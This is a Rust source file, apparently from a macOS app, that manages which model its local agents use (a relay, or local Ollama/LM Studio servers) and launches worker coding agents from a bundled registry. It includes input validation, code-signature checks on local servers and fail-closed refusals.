//! L4 on the desktop (web/docs/plans/teammate-agent.md, WS-F):
//! which model this Mac's local agents use, and running a worker adapter
//! (Claude Code, Codex, GitHub Copilot) instead of eve's launcher when a job asks for one.
//!
//! **What the bundle can do.** Both are off unless the agent bundle says it
//! supports them: `BUNDLE.json`'s `capabilities` lists `"local-model"` (its
//! launcher sends model calls to `LOCAL_AGENT_LOCAL_MODEL_*`) and `"workers"`
//! (its adapter keeps a worker inside the folder's fence, without the
//! person's own MCP servers or hooks). A bundle that doesn't list one never
//! gets it: an older launcher would ignore the local model and use the relay.
//!
//! **The model choice** is per Mac: the Native Intelligence model relay (the default, as
//! before L4), or a model on an OpenAI-compatible server the person runs on
//! this Mac, Ollama or LM Studio, each on its fixed loopback port
//! ([`LocalServer::base_url`]), or one the person added by address
//! ([`super::servers`], models-and-jobs phase 2). Like the off switch it is
//! native only: it changes in the tray (Local Agents → Model), or after the
//! person's yes in a native confirm that Settings can ask for
//! (`local_models_request_change`), and no command changes it by itself. The
//! webview runs code our server sends, and a page that could switch it back
//! to the relay would send the folders off the Mac against the person's
//! choice. `local_agent_status` says only whether it is a local model the
//! bundle runs (`localModel`, so the server can narrow its tools), never which.
//! The URL is always Rust's. It is kept in its own `model.json`, which builds
//! before L4 never rewrite.
//!
//! The Model submenu is there only when it offers a choice: the bundle runs
//! local models and a server on this Mac lists a chat model, or the choice
//! already isn't the relay (the way back). Rust looks for the two servers
//! (`GET <base>/models`, the OpenAI list) every [`WATCH_EVERY`] while a folder
//! is shared and local agents are on ([`watch`]), and before every start or
//! resume on a local model. A server counts only when every process of this
//! user's listening on its port is signed by its maker's Developer ID
//! ([`check_listener_on`], security review 2026-10-31): a free loopback port
//! is anyone's to take, and the job's folder would go to whoever did.
//!
//! **Workers** run the person's own coding agent CLI on their own account,
//! with network access. Which agents there are is data, not code: the
//! entries of the bundle's `workers/registry.json` ([`Registry`]: an id, a
//! label, the CLI's name), read only from the bundle on disk, never from the
//! page or the network. Every agent the registry lists and this computer has
//! installed is available, with nothing to tick (the owner's decision,
//! 2026-12-09: the tray's per-agent "Allow …" items are gone), on a bundle
//! that lists `"workers"` and carries the adapter and the registry
//! ([`WorkerFiles`]). What still needs the person is native: a yes in a
//! confirm before an agent first works in a folder ([`super::starts`]), and
//! a yes in a confirm before it runs background jobs unattended
//! ([`LocalAgentService::background_request`], which first checks the agent is
//! installed and signed in and, after the yes, sends it one test message:
//! [`super::setup`]).
//! The bundle ships no third party's code for them: the adapter, our own
//! script, starts the person's CLI itself. `local_agent_start { worker }`
//! names a registry id; Rust then runs the one adapter for every worker,
//! `<node> <bundle>/workers/worker.mjs` (in a dev checkout, the build of it:
//! `<agentDir>/.output/workers/worker.mjs`), with `LOCAL_AGENT_WORKER` (the id),
//! `LOCAL_AGENT_WORKER_BIN` (the CLI as found on the login shell's PATH,
//! named as the entry's `cli`; Native Intelligence never installs it) and
//! `LOCAL_AGENT_FENCE_DIR` (the folder of the job's fence markers, made just
//! before: [`super::fence`]). The job's folder (the adapter's cwd) is
//! `<root>/jobs/<id>`; the adapter makes the agent's private home inside it,
//! `<root>/jobs/<id>/home`, with links to the person's keychain folder and
//! login, so the only removal of a job's folder here
//! (a new job whose first launch failed) is `remove_dir_all`, which removes a
//! link and never follows it. The job keeps its worker, so a resume
//! relaunches the same one.
//! Everything else is eve's: the supervisor, stop and exit handling, the cap
//! and parking.
//!
//! A worker's session id is whatever the agent answered, and it travels in
//! JSON only, never on a command line. Still, it is only ever one this Mac
//! recorded from the adapter's own `session` line, 1 to 256 of
//! `[A-Za-z0-9._:-]` starting with a letter or digit ([`is_worker_session`],
//! the adapter's own rule; [`check_worker_resume`]): Rust records no other,
//! and a server-supplied id (`local_agent_start`'s `resume`) is refused unless
//! it is that one.
//!
//! A worker's edit job works in a worktree like eve's, and Rust commits when
//! it finishes, after checking again what the fence keeps out: a commit that
//! would add or change an auto-run config, anything in a `.git` or an `.app`
//! is refused whole ([`super::git::worker_commit_refuses`]).
//!
//! **A pull request** from a worker goes the way our own agent's does: its
//! `finish { pull_request }` makes the adapter send the same `push` prompt
//! line, Rust commits at once (after the sweep of its fence outside the
//! adapter's tree, and the commit-time refusal above), asks the person
//! natively, and on a yes pushes exactly that commit as the person and opens
//! the pull request, through their `gh` or the server's route
//! (`POST /api/local-agent/sessions/<jobId>/pull-request`) with the session
//! token Rust holds for the job. The worker itself never gets that token, nor
//! any Native Intelligence credential. Fence-widening prompts stay refused
//! for workers ([`NO_WIDER_FENCE`]).
//!
//! **Fail closed.** A job never reaches the relay against the choice:
//! - local model: the launcher gets the local server and no relay URL (its
//!   session token still comes, for the Native Intelligence tools: teammate-agent C1);
//! - worker: neither relay variable nor the dev key; it uses its vendor;
//! - while the model is local, worker jobs in a folder are refused (a worker
//!   sends the folder to its vendor). A background job (phase 5) runs: it is
//!   given no folder of this computer's and only our tools (2026-12-08);
//! - switching to a local model stops or parks the jobs still on the relay or
//!   a worker in a folder;
//! - a coding agent is no longer switched on or off in the tray (2026-12-09):
//!   what can be taken back is the person's yes. Removing an agent in
//!   Settings › Model providers (`local_agent_background_request { allow:
//!   false }`, no confirm) forgets its folders' yeses and its background yes
//!   and stops (or parks) its jobs; switching Local Agents off stops every
//!   job and forgets every agent's yeses. A yes clicked in a confirm that was
//!   up while it was taken back is not kept.
//!
//! Every refusal happens in the command handler ([`LocalAgentService::check_start`]),
//! before a slot is taken, an idle job parked or a worktree made, and none
//! names the model or its server (the page runs server code). The actor
//! re-checks the result against the choice of the moment when it launches
//! ([`Actor::run_spec`]).

use crate::sidecar::NoConsole;
use std::collections::HashMap;
use std::future::Future;
use std::io::Write;
use std::path::{Path, PathBuf};
use std::pin::Pin;
use std::sync::{Arc, OnceLock};
use std::time::Duration;

use serde::{Deserialize, Serialize};
use serde_json::Value;
use tokio::sync::{mpsc, oneshot};

use super::config::{is_executable, LaunchConfig, Resolver, MODEL_RELAY_PATH};
use super::state::{create_private_dir, Job};
use super::{Actor, Checked, LocalAgentService, Reply};

/// How often Rust looks for the servers while a folder is shared.
pub const WATCH_EVERY: Duration = Duration::from_secs(30);
/// How long one server gets to list its models.
const DETECT_TIMEOUT: Duration = Duration::from_millis(1_500);
/// Largest model list read.
const MAX_LIST_BYTES: usize = 1 << 20;
/// Models kept per server.
const MAX_MODELS: usize = 100;
/// Ollama's tags for models it runs on ollama.com, not this Mac ([`drop_remote`]).
const OLLAMA_CLOUD_SUFFIX: &str = "-cloud";
/// Models the tray lists per server (the chosen one always, besides).
const MENU_MODELS: usize = 15;
/// Longest model id.
const MAX_MODEL_ID: usize = 256;
/// The longest model id a menu title shows, in characters.
const TITLE_MODEL_MAX: usize = 40;
/// The bundle capabilities ([`Caps`]).
const CAP_LOCAL_MODEL: &str = "local-model";
const CAP_WORKERS: &str = "workers";
/// The model choice and the person's yeses, in `<app_data>/local-agent/`.
const STORE_FILE: &str = "model.json";
/// Where the person changes them.
const WHERE: &str = "the menu bar's Local Agents → Model";
/// The stored choice doesn't parse (a newer Native Intelligence wrote it, or a hand edit).
const UNREADABLE: &str =
    "this Mac's model choice can't be read by this version of Native Intelligence; pick one again in the menu bar's \
     Local Agents → Model";
/// A local model that isn't served right now; the page is told no more.
const LOCAL_DOWN: &str = "the local model this Mac uses isn't available right now (is its app running?); open \
                          it, or pick another model in the menu bar's Local Agents → Model";
const NO_LOCAL_SUPPORT: &str =
    "this build of Native Intelligence can't run a local model; pick Native Intelligence in the menu bar's Local Agents → Model";
/// A worker's `fence` prompt (teammate C3) is refused with this: nothing on
/// the Mac could hold the person's own CLI to a wider fence.
pub const NO_WIDER_FENCE: &str = "a coding agent's access can't be widened";
/// A job keeps the model mode its session was claimed with ([`check_mode`]).
const MODE_NOW_LOCAL: &str =
    "this job ran on Native Intelligence's model, and this Mac has since switched to a local model; start a new job to use it";
const MODE_NOW_RELAY: &str =
    "this job ran on this Mac's local model, and this Mac has since switched to Native Intelligence's model; start a new job to use it";
/// A worker's session id is only ever one this Mac recorded ([`check_worker_resume`]).
const FOREIGN_SESSION: &str =
    "a coding agent's job resumes only on a session this Mac recorded for it; start a new job";
const BAD_SESSION: &str = "this job's session isn't one a coding agent can resume; start a new job";
/// A start named a model or effort with no coding agent (721): our own agent runs on the Mac's model.
pub(super) const CHOICE_WITHOUT_WORKER: &str = "a model and an effort are chosen only for your own coding agent; Native Intelligence's agent runs on this Mac's model";

/// A start for a job named another model or effort than the job keeps (721):
/// refused, never the old one silently. A start that names none keeps its own.
pub fn check_same_choice(recorded: &(Option<String>, Option<String>), asked: (Option<&str>, Option<&str>)) -> Result<(), String> {
    if asked.0.is_none() && asked.1.is_none() {
        return Ok(());
    }
    if (recorded.0.as_deref(), recorded.1.as_deref()) == asked {
        return Ok(());
    }
    Err("this job runs on the model and effort it was started with; start a new job to use another".into())
}

/// Something changed between the handler's checks and the launch.
pub(super) const CHANGED: &str = "this Mac's model or coding agents changed while the job was starting; start it again";
/// The bundle has no usable registry or adapter ([`WorkerFiles::present`]),
/// or doesn't list `"workers"`.
const NO_WORKERS: &str = "this build of Native Intelligence can't run coding agents yet";

/// The one adapter every worker runs, in the bundle's `workers/`. Bundles
/// before it named it `acp` and needed an `acp/` folder of third-party
/// adapters beside: those offer no workers here.
const ADAPTER: &str = "worker";
/// The agents, as data, beside it.
const REGISTRY_FILE: &str = "registry.json";
/// Largest registry read, entries kept, and an entry's longest label and
/// CLI name.
const MAX_REGISTRY_BYTES: u64 = 64 * 1024;
const MAX_WORKERS: usize = 32;
const MAX_LABEL: usize = 40;
const MAX_CLI: usize = 64;
/// A worker session id's longest (the adapter's `SESSION_ID`).
const MAX_WORKER_SESSION: usize = 256;

/// A coding agent a job can run on instead of eve: one entry of the
/// bundle's registry ([`Registry`]).
#[derive(Debug, Clone, PartialEq, Eq, Hash)]
pub struct Worker {
    /// The registry key: what the page sends, `model.json` stores and the
    /// adapter gets as `LOCAL_AGENT_WORKER` (`claude-code`).
    pub id: String,
    /// Its name in sentences, menus and confirms (`Claude Code`).
    pub label: String,
    /// The executable looked up on the login shell's PATH (`claude`).
    pub cli: String,
    /// The models a job may be started on (721): the registry's `models`,
    /// each with the efforts it takes. Empty: its default model only.
    pub models: Vec<WorkerModel>,
    /// The efforts its default model takes (the registry's `efforts`).
    pub efforts: Vec<String>,
    /// It may run the server's background jobs, unattended and restricted
    /// (the registry's `backgroundJobs`, models-and-jobs phase 5). Absent:
    /// false.
    pub background_jobs: bool,
}

/// A model a job may be started on, as the CLI takes its id (721).
#[derive(Debug, Clone, PartialEq, Eq, Hash, Serialize)]
pub struct WorkerModel {
    pub id: String,
    pub label: String,
    pub efforts: Vec<String>,
}

/// The longest model or effort id (the server's MODEL_CHOICE_RE, migration 721's CHECK).
const MAX_MODEL_CHOICE: usize = 100;
/// The most models, and efforts per model, a registry entry may list.
const MAX_WORKER_MODELS: usize = 32;
const MAX_WORKER_EFFORTS: usize = 8;

/// A model's or effort's id, as the page, the server and the adapter take
/// it: 1 to 100 of ASCII letters, digits and `.`, `-`, `_`, `:`, `/`.
pub fn is_model_choice(s: &str) -> bool {
    !s.is_empty() && s.len() <= MAX_MODEL_CHOICE && s.bytes().all(|b| b.is_ascii_alphanumeric() || b"._:/-".contains(&b))
}

/// `local_agent_start`'s `model` and `effort`, before the registry is read: their shape only.
pub fn check_model_choice_shape(model: Option<&str>, effort: Option<&str>) -> Result<(), String> {
    if model.is_some_and(|m| !is_model_choice(m)) {
        return Err("model is not a model's id".into());
    }
    if effort.is_some_and(|e| !is_model_choice(e)) {
        return Err("effort is not an effort's id".into());
    }
    Ok(())
}

/// A job's model and effort against its worker's registry entry (721): only
/// ones it lists, the effort one its model (or, with none, its default
/// model) takes. The adapter checks the same before it starts the CLI.
pub fn check_model_choice(worker: &Worker, model: Option<&str>, effort: Option<&str>) -> Result<(), String> {
    let name = &worker.label;
    let efforts = match model {
        None => &worker.efforts,
        Some(m) => match worker.models.iter().find(|x| x.id == m) {
            Some(found) => &found.efforts,
            None => return Err(format!("{name} can't be started on {m} by this version of Native Intelligence: pick another model, or its default")),
        },
    };
    if let Some(e) = effort {
        if !efforts.iter().any(|x| x == e) {
            let which = model.map_or_else(|| format!("{name}'s default model"), str::to_string);
            return Err(format!("{which} doesn't take {e} effort here: pick another, or its default"));
        }
    }
    Ok(())
}

/// A registry entry's effort list: distinct ids in the model-choice shape, at most [`MAX_WORKER_EFFORTS`].
fn parse_worker_efforts(v: Option<&Value>, bad: &dyn Fn(&str) -> String) -> Result<Vec<String>, String> {
    let Some(v) = v else { return Ok(Vec::new()) };
    let list = v.as_array().ok_or_else(|| bad("has efforts that aren't a list"))?;
    let mut out: Vec<String> = Vec::new();
    for e in list {
        let e = e.as_str().filter(|e| is_model_choice(e)).ok_or_else(|| bad("has an effort that isn't an effort's id"))?;
        if out.iter().any(|x| x == e) {
            return Err(bad("lists an effort twice"));
        }
        out.push(e.to_string());
    }
    if out.len() > MAX_WORKER_EFFORTS {
        return Err(bad("lists too many efforts"));
    }
    Ok(out)
}

/// A registry entry's models (721): each `{id, label, efforts}`, ids distinct, at most [`MAX_WORKER_MODELS`].
fn parse_worker_models(v: Option<&Value>, bad: &dyn Fn(&str) -> String) -> Result<Vec<WorkerModel>, String> {
    let Some(v) = v else { return Ok(Vec::new()) };
    let list = v.as_array().ok_or_else(|| bad("has models that aren't a list"))?;
    if list.len() > MAX_WORKER_MODELS {
        return Err(bad("lists too many models"));
    }
    let mut out: Vec<WorkerModel> = Vec::new();
    for m in list {
        let m = m.as_object().ok_or_else(|| bad("has a model that isn't an object"))?;
        let id = m.get("id").and_then(Value::as_str).filter(|i| is_model_choice(i)).ok_or_else(|| bad("has a model without a usable id"))?;
        if out.iter().any(|x| x.id == id) {
            return Err(bad("lists a model twice"));
        }
        let label = m.get("label").and_then(Value::as_str).filter(|l| is_label(l)).ok_or_else(|| bad("has a model without a usable label"))?;
        out.push(WorkerModel {
            id: id.to_string(),
            label: label.to_string(),
            efforts: parse_worker_efforts(m.get("efforts"), bad)?,
        });
    }
    Ok(out)
}

/// The folder a remembered yes names for a grant at `grant_path`: its
/// realpath now, only while that is the grant's path itself (grants are kept
/// as realpaths, and compared as such: [`super::folder::canonical_dir`]).
fn yes_folder(grant_path: &str) -> Option<String> {
    let real = super::folder::canonical_dir(Path::new(grant_path)).ok()?;
    (real.to_str() == Some(grant_path)).then(|| grant_path.to_string())
}

/// A registry key, as the adapter's registry has it: a lowercase letter,
/// then up to 31 lowercase letters, digits or `-`.
pub fn is_worker_id(id: &str) -> bool {
    let b = id.as_bytes();
    !b.is_empty()
        && b.len() <= 32
        && b[0].is_ascii_lowercase()
        && b.iter().all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || *c == b'-')
}

/// `local_agent_start`'s `worker`, before the registry is read: its shape only.
pub fn check_worker_id(id: &str) -> Result<(), String> {
    if is_worker_id(id) {
        Ok(())
    } else {
        Err("worker is not a coding agent's id".into())
    }
}

/// A label shown in the tray and in a native confirm: plain ASCII words.
fn is_label(s: &str) -> bool {
    !s.is_empty()
        && s.len() <= MAX_LABEL
        && s.trim() == s
        && !s.contains("  ")
        && s.bytes().all(|b| b.is_ascii_alphanumeric() || b" .+_-".contains(&b))
}

/// An executable's name, never a path or a flag.
fn is_cli_name(s: &str) -> bool {
    let b = s.as_bytes();
    !b.is_empty()
        && b.len() <= MAX_CLI
        && b[0].is_ascii_alphanumeric()
        && b.iter().all(|c| c.is_ascii_alphanumeric() || b"._-".contains(c))
}

/// The bundle's `workers/registry.json`: the coding agents it can run, by
/// id. Only `label` and `cli` are Rust's; the rest of each entry (its
/// driver, its environment, its login, any field a later bundle adds) is the
/// adapter's, which checks it again, and is never required here. Read from
/// the signed bundle on disk only.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct Registry {
    /// By id.
    workers: Vec<Worker>,
}

impl Registry {
    /// A malformed registry is a broken bundle: all of it is refused, and
    /// with it every worker.
    pub fn parse(bytes: &[u8]) -> Result<Registry, String> {
        // A key twice (an agent, or a field of one) is a broken file, never
        // "the last one wins".
        serde_json::from_slice::<NoDuplicateKeys>(bytes)
            .map_err(|e| format!("the coding agents' registry doesn't parse: {e}"))?;
        let v: Value = serde_json::from_slice(bytes).map_err(|e| format!("the coding agents' registry doesn't parse: {e}"))?;
        let entries = v.as_object().ok_or("the coding agents' registry isn't an object")?;
        if entries.is_empty() || entries.len() > MAX_WORKERS {
            return Err(format!("the coding agents' registry lists {} agents (1 to {MAX_WORKERS})", entries.len()));
        }
        let mut workers = Vec::with_capacity(entries.len());
        for (id, entry) in entries {
            let bad = |what: &str| format!("the coding agents' registry: {id:?} {what}");
            if !is_worker_id(id) {
                return Err(bad("isn't a worker id"));
            }
            let entry = entry.as_object().ok_or_else(|| bad("isn't an object"))?;
            let field = |name: &str| entry.get(name).and_then(Value::as_str);
            let label = field("label").filter(|l| is_label(l)).ok_or_else(|| bad("has no usable label"))?;
            let cli = field("cli").filter(|c| is_cli_name(c)).ok_or_else(|| bad("has no usable cli"))?;
            // 721: a registry before it lists none (its default model and effort only).
            let models = parse_worker_models(entry.get("models"), &bad)?;
            let efforts = parse_worker_efforts(entry.get("efforts"), &bad)?;
            // Phase 5: absent is false; anything but a boolean is a broken file.
            let background_jobs = match entry.get("backgroundJobs") {
                None => false,
                Some(v) => v.as_bool().ok_or_else(|| bad("has a backgroundJobs that isn't true or false"))?,
            };
            workers.push(Worker {
                id: id.clone(),
                label: label.to_string(),
                cli: cli.to_string(),
                models,
                efforts,
                background_jobs,
            });
        }
        workers.sort_by(|a, b| a.id.cmp(&b.id));
        Ok(Registry { workers })
    }

    /// The registry at `path` (at most [`MAX_REGISTRY_BYTES`]).
    pub fn load(path: &Path) -> Result<Registry, String> {
        let meta = std::fs::metadata(path).map_err(|e| format!("{} can't be read: {e}", path.display()))?;
        if !meta.is_file() || meta.len() > MAX_REGISTRY_BYTES {
            return Err(format!("{} isn't a registry file", path.display()));
        }
        let bytes = std::fs::read(path).map_err(|e| format!("{} can't be read: {e}", path.display()))?;
        Registry::parse(&bytes)
    }

    pub fn workers(&self) -> &[Worker] {
        &self.workers
    }

    pub fn get(&self, id: &str) -> Option<&Worker> {
        self.workers.iter().find(|w| w.id == id)
    }

    /// `id`, or the refusal of a worker this bundle doesn't know.
    pub fn resolve(&self, id: &str) -> Result<&Worker, String> {
        self.get(id).ok_or_else(|| {
            let ids: Vec<String> = self.workers.iter().map(|w| format!("\"{}\"", w.id)).collect();
            format!("worker must be one of {}", ids.join(", "))
        })
    }
}

/// Any JSON, refused if an object anywhere in it has a key twice.
struct NoDuplicateKeys;

impl<'de> Deserialize<'de> for NoDuplicateKeys {
    fn deserialize<D: serde::Deserializer<'de>>(d: D) -> Result<Self, D::Error> {
        struct Visit;
        impl<'de> serde::de::Visitor<'de> for Visit {
            type Value = NoDuplicateKeys;
            fn expecting(&self, f: &mut std::fmt::Formatter) -> std::fmt::Result {
                f.write_str("JSON")
            }
            fn visit_map<A: serde::de::MapAccess<'de>>(self, mut map: A) -> Result<NoDuplicateKeys, A::Error> {
                let mut seen = std::collections::HashSet::new();
                while let Some(key) = map.next_key::<String>()? {
                    if !seen.insert(key.clone()) {
                        return Err(serde::de::Error::custom(format!("{key:?} appears twice")));
                    }
                    map.next_value::<NoDuplicateKeys>()?;
                }
                Ok(NoDuplicateKeys)
            }
            fn visit_seq<A: serde::de::SeqAccess<'de>>(self, mut seq: A) -> Result<NoDuplicateKeys, A::Error> {
                while seq.next_element::<NoDuplicateKeys>()?.is_some() {}
                Ok(NoDuplicateKeys)
            }
            fn visit_bool<E>(self, _: bool) -> Result<NoDuplicateKeys, E> {
                Ok(NoDuplicateKeys)
            }
            fn visit_i64<E>(self, _: i64) -> Result<NoDuplicateKeys, E> {
                Ok(NoDuplicateKeys)
            }
            fn visit_u64<E>(self, _: u64) -> Result<NoDuplicateKeys, E> {
                Ok(NoDuplicateKeys)
            }
            fn visit_f64<E>(self, _: f64) -> Result<NoDuplicateKeys, E> {
                Ok(NoDuplicateKeys)
            }
            fn visit_str<E>(self, _: &str) -> Result<NoDuplicateKeys, E> {
                Ok(NoDuplicateKeys)
            }
            fn visit_unit<E>(self) -> Result<NoDuplicateKeys, E> {
                Ok(NoDuplicateKeys)
            }
        }
        d.deserialize_any(Visit)
    }
}

/// Where a bundle keeps what its workers need: the app's bundle itself, or
/// in a dev checkout its build, `<agentDir>/.output`
/// (`scripts/local-agent/build.sh`), since the adapter can't run from source.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct WorkerFiles {
    /// `workers/worker.mjs`: what `<node>` runs for every worker.
    pub adapter: PathBuf,
    /// `workers/registry.json`.
    pub registry: PathBuf,
}

impl WorkerFiles {
    /// A launch's: a launcher run from TypeScript is a dev checkout's. Any
    /// other launcher (the tests' stand-ins) names the adapter by its own
    /// extension, beside it in the bundle's layout.
    pub fn for_launch(launch: &LaunchConfig) -> WorkerFiles {
        let agent = Path::new(&launch.agent_dir);
        match launch.launcher.extension().and_then(|e| e.to_str()).unwrap_or("mjs") {
            "ts" => WorkerFiles::under(&agent.join(".output"), "mjs"),
            ext => WorkerFiles::under(agent, ext),
        }
    }

    /// The watcher's, which has no launch: `from_source`, a dev checkout.
    pub fn for_agent(agent_dir: &Path, from_source: bool) -> WorkerFiles {
        if from_source {
            WorkerFiles::under(&agent_dir.join(".output"), "mjs")
        } else {
            WorkerFiles::under(agent_dir, "mjs")
        }
    }

    fn under(root: &Path, ext: &str) -> WorkerFiles {
        WorkerFiles {
            adapter: root.join("workers").join(format!("{ADAPTER}.{ext}")),
            registry: root.join("workers").join(REGISTRY_FILE),
        }
    }

    /// Both are there: without either, workers are off (quietly: an older
    /// bundle has its `acp.mjs` instead, and that is not a broken one).
    pub fn present(&self) -> bool {
        self.adapter.is_file() && self.registry.is_file()
    }

    /// The registry, when everything a worker needs is there and it parses.
    /// A broken one is logged once per reason and counts as none.
    pub fn registry_if_complete(&self) -> Option<Registry> {
        // Off on every other system: nothing there yet holds a worker's whole
        // process tree to its job (see `fence`'s notes on Windows).
        if !cfg!(target_os = "macos") || !self.present() {
            return None;
        }
        match Registry::load(&self.registry) {
            Ok(r) => Some(r),
            Err(e) => {
                note_registry(&e);
                None
            }
        }
    }
}

/// The app log says when the registry can't be used, once per reason.
fn note_registry(why: &str) {
    static LAST: std::sync::Mutex<String> = std::sync::Mutex::new(String::new());
    let Ok(mut last) = LAST.lock() else { return };
    if *last != why {
        crate::log_to_file(&format!("[local-agent] coding agents are off: {why}"));
        *last = why.to_string();
    }
}

/// An OpenAI-compatible model server on this Mac, on its default port.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum LocalServer {
    Ollama,
    LmStudio,
}

impl LocalServer {
    pub const ALL: [LocalServer; 2] = [LocalServer::Ollama, LocalServer::LmStudio];

    pub fn as_str(self) -> &'static str {
        match self {
            LocalServer::Ollama => "ollama",
            LocalServer::LmStudio => "lmstudio",
        }
    }

    pub fn parse(s: &str) -> Option<LocalServer> {
        LocalServer::ALL.into_iter().find(|v| v.as_str() == s)
    }

    pub fn name(self) -> &'static str {
        match self {
            LocalServer::Ollama => "Ollama",
            LocalServer::LmStudio => "LM Studio",
        }
    }

    /// Its OpenAI-compatible API: loopback only, and Rust's alone.
    pub fn base_url(self) -> &'static str {
        match self {
            LocalServer::Ollama => "http://127.0.0.1:11434/v1",
            LocalServer::LmStudio => "http://127.0.0.1:1234/v1",
        }
    }

    /// [`LocalServer::base_url`]'s port.
    pub fn port(self) -> u16 {
        match self {
            LocalServer::Ollama => 11434,
            LocalServer::LmStudio => 1234,
        }
    }

    /// What the process listening on its port must be signed as
    /// ([`check_listener_on`]): its maker's Developer ID team, Infra
    /// Technologies for Ollama (the app and the `ollama` server inside it),
    /// Element Labs for LM Studio (the app, its helpers and `lms`).
    pub fn requirement(self) -> &'static str {
        match self {
            LocalServer::Ollama => "anchor apple generic and certificate leaf[subject.OU] = \"3MU9H2V9Y9\"",
            LocalServer::LmStudio => "anchor apple generic and certificate leaf[subject.OU] = \"D65G88RHWN\"",
        }
    }
}

/// The model this Mac's local agents use.
#[derive(Debug, Clone, PartialEq, Eq, Default, Serialize, Deserialize)]
#[serde(tag = "kind", rename_all = "lowercase", deny_unknown_fields)]
pub enum ModelChoice {
    /// The Native Intelligence model relay (`<origin>/api/local-agent/model`).
    #[default]
    Relay,
    /// A model on a server on this Mac, by its id in the server's list.
    Local { server: LocalServer, model: String },
    /// A model on a server the person added by address, with their yes on
    /// this computer ([`super::servers`], models-and-jobs phase 2): `url` is
    /// one of model.json's `servers`. A build before it can't read this
    /// choice and refuses launches until the person picks again.
    Added { url: String, model: String },
}

impl ModelChoice {
    pub fn is_relay(&self) -> bool {
        *self == ModelChoice::Relay
    }

    /// model.json's `model`: absent for the relay. Kept as raw JSON, so a
    /// value this build can't read (a newer Native Intelligence's) survives a save
    /// untouched; until the person picks again, launches are refused.
    pub fn from_stored(stored: Option<&Value>) -> Result<ModelChoice, String> {
        let Some(v) = stored else { return Ok(ModelChoice::Relay) };
        let choice: ModelChoice = serde_json::from_value(v.clone()).map_err(|_| UNREADABLE.to_string())?;
        match &choice {
            ModelChoice::Local { model, .. } => check_model_id(model).map_err(|_| UNREADABLE.to_string())?,
            ModelChoice::Added { url, model } => {
                check_model_id(model).map_err(|_| UNREADABLE.to_string())?;
                let ok = super::servers::check_url(url).is_ok_and(|u| &u.url == url);
                if !ok {
                    return Err(UNREADABLE.into());
                }
            }
            ModelChoice::Relay => {}
        }
        Ok(choice)
    }

    pub fn to_stored(&self) -> Option<Value> {
        match self {
            ModelChoice::Relay => None,
            local => serde_json::to_value(local).ok(),
        }
    }

    /// How menus and the app log name it (never the page: it runs server code).
    pub fn label(&self) -> String {
        match self {
            ModelChoice::Relay => "Native Intelligence".into(),
            ModelChoice::Local { server, model } => format!("{model} ({})", server.name()),
            ModelChoice::Added { url, model } => format!("{model} ({url}, added by you)"),
        }
    }

    /// Its tray item's id (after the tray's prefix): `relay`, or
    /// `<server>:<model>`. Model ids may hold `:` and `/`; only the first
    /// `:` splits.
    pub fn menu_id(&self) -> String {
        match self {
            ModelChoice::Relay => "relay".into(),
            ModelChoice::Local { server, model } => format!("{}:{model}", server.as_str()),
            // Not a tray choice (it is picked in Settings, with a yes here): an id no click maps back.
            ModelChoice::Added { .. } => "added".into(),
        }
    }

    pub fn from_menu_id(id: &str) -> Option<ModelChoice> {
        if id == "relay" {
            return Some(ModelChoice::Relay);
        }
        let (server, model) = id.split_once(':')?;
        check_model_id(model).ok()?;
        Some(ModelChoice::Local {
            server: LocalServer::parse(server)?,
            model: model.to_string(),
        })
    }
}

/// A model id as a server lists it, fit for one env value: 1 to
/// [`MAX_MODEL_ID`] printable ASCII characters, no spaces.
pub fn check_model_id(id: &str) -> Result<(), String> {
    if id.is_empty() || id.len() > MAX_MODEL_ID || !id.bytes().all(|b| b.is_ascii_graphic()) {
        return Err(format!("a model id is 1 to {MAX_MODEL_ID} printable ASCII characters"));
    }
    Ok(())
}

/// What the agent bundle says it can do (`BUNDLE.json` `capabilities`).
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub struct Caps {
    pub local_model: bool,
    pub workers: bool,
}

/// `<agent>/BUNDLE.json`'s capabilities. A missing or unreadable file, or
/// no `capabilities`, is nothing.
pub fn bundle_caps(agent_dir: &Path) -> Caps {
    let Ok(bytes) = std::fs::read(agent_dir.join("BUNDLE.json")) else {
        return Caps::default();
    };
    let Ok(v) = serde_json::from_slice::<Value>(&bytes) else {
        return Caps::default();
    };
    let has = |cap: &str| {
        v.get("capabilities")
            .and_then(Value::as_array)
            .is_some_and(|a| a.iter().any(|c| c.as_str() == Some(cap)))
    };
    Caps {
        local_model: has(CAP_LOCAL_MODEL),
        workers: has(CAP_WORKERS),
    }
}

/// What Rust found on one server.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Detected {
    pub server: LocalServer,
    /// It answered `GET <base>/models` with an OpenAI model list.
    pub running: bool,
    /// Its chat models in its order (embedding models left out).
    pub models: Vec<String>,
    /// Something answered on its port but isn't used ([`check_listener_on`]):
    /// the tray's Model menu says why ([`Refused::note`]).
    pub refused: Option<&'static str>,
}

impl Detected {
    fn serves(&self, model: &str) -> bool {
        self.running && self.models.iter().any(|m| m == model)
    }

    /// It offers something to pick.
    fn offers(&self) -> bool {
        self.running && !self.models.is_empty()
    }

    fn down(server: LocalServer) -> Detected {
        Detected {
            server,
            running: false,
            models: Vec::new(),
            refused: None,
        }
    }
}

/// The ids in an OpenAI `GET /models` answer: `None` unless it is one. Ids
/// that are no use as an env value are skipped, as are embedding models.
pub fn parse_models(body: &[u8]) -> Option<Vec<String>> {
    let list: Value = serde_json::from_slice(body).ok()?;
    let mut out: Vec<String> = Vec::new();
    for entry in list.get("data")?.as_array()? {
        let Some(id) = entry.get("id").and_then(Value::as_str) else { continue };
        if check_model_id(id).is_err() || id.to_ascii_lowercase().contains("embed") || out.iter().any(|m| m == id) {
            continue;
        }
        out.push(id.to_string());
        if out.len() == MAX_MODELS {
            break;
        }
    }
    Some(out)
}

/// Loopback only: no proxy, no redirects, short timeouts. Built once; if it
/// can't be, every server counts as not running.
fn detect_client() -> Option<&'static reqwest::Client> {
    static CLIENT: OnceLock<Option<reqwest::Client>> = OnceLock::new();
    CLIENT
        .get_or_init(|| {
            reqwest::Client::builder()
                .no_proxy()
                .redirect(reqwest::redirect::Policy::none())
                .connect_timeout(Duration::from_millis(500))
                .timeout(DETECT_TIMEOUT)
                .build()
                .ok()
        })
        .as_ref()
}

/// Ask the server at `base` for its models.
